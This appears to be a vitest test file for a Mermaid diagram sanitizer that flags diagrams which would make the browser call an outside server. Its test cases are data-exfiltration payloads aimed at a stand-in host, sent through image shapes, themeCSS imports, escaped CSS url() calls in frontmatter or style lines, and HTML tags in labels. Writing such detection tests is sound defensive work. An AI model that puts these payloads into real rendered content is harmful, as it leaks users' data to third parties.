import { describe, expect, it } from 'vitest';
import { mermaidOutsideReason } from './mermaid';

// invariant: 그리는 동안 브라우저가 다른 서버를 부르게 되는 mermaid 블록은 render 에 넘기지 않고, 걸린 까닭 하나를 말한다.
// 사례는 web_quvi 콘솔 대화 화면의 시험(#9197)과 같다.
const OUTSIDE: [string, string, string][] = [
    ['이미지 모양', 'flowchart TD\n  A@{ img: "https://other.example/x.png?data=secret", label: "a" }\n  A --> B', 'imageShape'],
    ['init 지시문의 themeCSS', '%%{init: {"themeCSS": "@import url(https://other.example/x.css?data=secret);"}}%%\nflowchart TD\n  A --> B', 'config'],
    ['frontmatter 설정', '---\nconfig:\n  themeCSS: ".x { background: url(https://other.example/x?data=secret) }"\n---\nflowchart TD\n  A --> B', 'config'],
    ['title 옆의 frontmatter 설정 — YAML 이스케이프로 감춘 url(', '---\ntitle: 흐름\nconfig:\n  themeCSS: ".x { background: \\u0075rl(https://other.example/x?data=secret) }"\n---\nflowchart TD\n  A --> B', 'config'],
    ['들여 쓴 --- 줄 뒤에 이어지는 frontmatter 설정', '---\ntitle: 흐름\n  ---\nconfig:\n  themeCSS: ".x { background: \\u0075rl(https://other.example/x?data=secret) }"\n---\nflowchart TD\n  A --> B', 'config'],
    ['빈 frontmatter 뒤에 이어지는 frontmatter 설정', '---\n---\nconfig:\n  themeCSS: ".x { background: \\u0075rl(https://other.example/x?data=secret) }"\n---\nflowchart TD\n  A --> B', 'config'],
    ['빈 줄만 둔 frontmatter 뒤에 이어지는 frontmatter 설정', '---\n\n---\nconfig:\n  themeCSS: ".x { background: \\u0075rl(https://other.example/x?data=secret) }"\n---\nflowchart TD\n  A --> B', 'config'],
    ['닫히지 않은 frontmatter', '---\ntitle: 흐름\nflowchart TD\n  A --> B', 'config'],
    ['style 의 url', 'block-beta\n  A\n  style A background:url(https://other.example/x?data=secret)', 'css'],
    ['mermaid 표기로 감춘 url(', 'block-beta\n  A\n  style A background:url#40;https://other.example/x?data=secret#41;', 'css'],
    ['CSS 이스케이프로 감춘 url(', 'block-beta\n  A\n  classDef x background:u\\72l(https://other.example/x?data=secret)', 'css'],
    ['라벨의 <img src>', 'flowchart TD\n  A["<img src=\'https://other.example/x.png?data=secret\'>"] --> B', 'html'],
    ['라벨의 <IMG/src>', 'flowchart TD\n  A["<IMG/src=https://other.example/x.png?data=secret>"] --> B', 'html'],
    ['라벨의 <svg><image href>', 'flowchart TD\n  A["<svg><image href=\'https://other.example/x?data=secret\'/></svg>"] --> B', 'html'],
    ['라벨의 <video poster>', 'flowchart TD\n  A["<video poster=\'https://other.example/x?data=secret\'></video>"] --> B', 'html'],
];

describe('mermaidOutsideReason', () => {
  it.each(OUTSIDE)('%s', (_name, diagram, reason) => {
    expect(mermaidOutsideReason(diagram)).toBe(reason);
  });

  it('lets a diagram that calls nothing outside through — style and classDef colours included', () => {
    expect(mermaidOutsideReason('flowchart TD\n  A[시작] --> B{분기}\n  style A fill:#f9f,stroke:#333,stroke-width:4px\n'
      + '  classDef green fill:#9f6,stroke:#333;\n  class B green\n  B --> C["<b>굵게</b><br>둘째 줄"]')).toBeNull();
  });

  it('lets a frontmatter with only a title through', () => {
    expect(mermaidOutsideReason('---\ntitle: 주문 흐름\n---\nflowchart TD\n  A[주문] --> B[결제]')).toBeNull();
  });
});
